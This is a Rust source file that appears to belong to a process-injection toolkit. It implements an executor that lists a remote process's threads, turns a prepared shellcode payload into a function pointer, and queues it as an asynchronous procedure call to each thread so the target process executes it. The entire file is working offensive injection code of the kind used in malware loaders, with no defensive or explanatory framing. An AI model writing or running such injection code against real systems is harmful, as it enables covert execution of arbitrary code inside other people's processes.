use windows::Win32::Foundation::PAPCFUNC;

use super::Executor;
use crate::payload::Payload;
use crate::wrappers::RemoteProcess;
pub(super) struct QueueUserAPCExecutor;

type PapcFunc = unsafe extern "system" fn(usize);

impl Executor for QueueUserAPCExecutor {
    fn execute(
        remote_process: &mut RemoteProcess,
        payload: Box<dyn Payload>,
    ) -> Result<(), Box<dyn std::error::Error>> {
        // 1. get & enumerate threads of remote proc
        let threads = remote_process.get_threads()?;
        println!("Found {} threads", threads.len());

        // 2.1 cast shellcode to fn pointer
        let prepared_payload = payload.prepare(remote_process)?;
        let p_thread_start_func: PapcFunc =
            unsafe { std::mem::transmute(prepared_payload.consume()) };

        println!(
            "Created thread start function pointer: {p_thread_start_func:p}"
        );

        // 2.2 Queue APC to each thread
        for remote_thread in threads {
            // todo: should we do it on all threads?
            let p_apc_func: PAPCFUNC = Some(p_thread_start_func);
            remote_thread.queue_user_apc(p_apc_func, 0)?;
        }

        Ok(())
    }
}
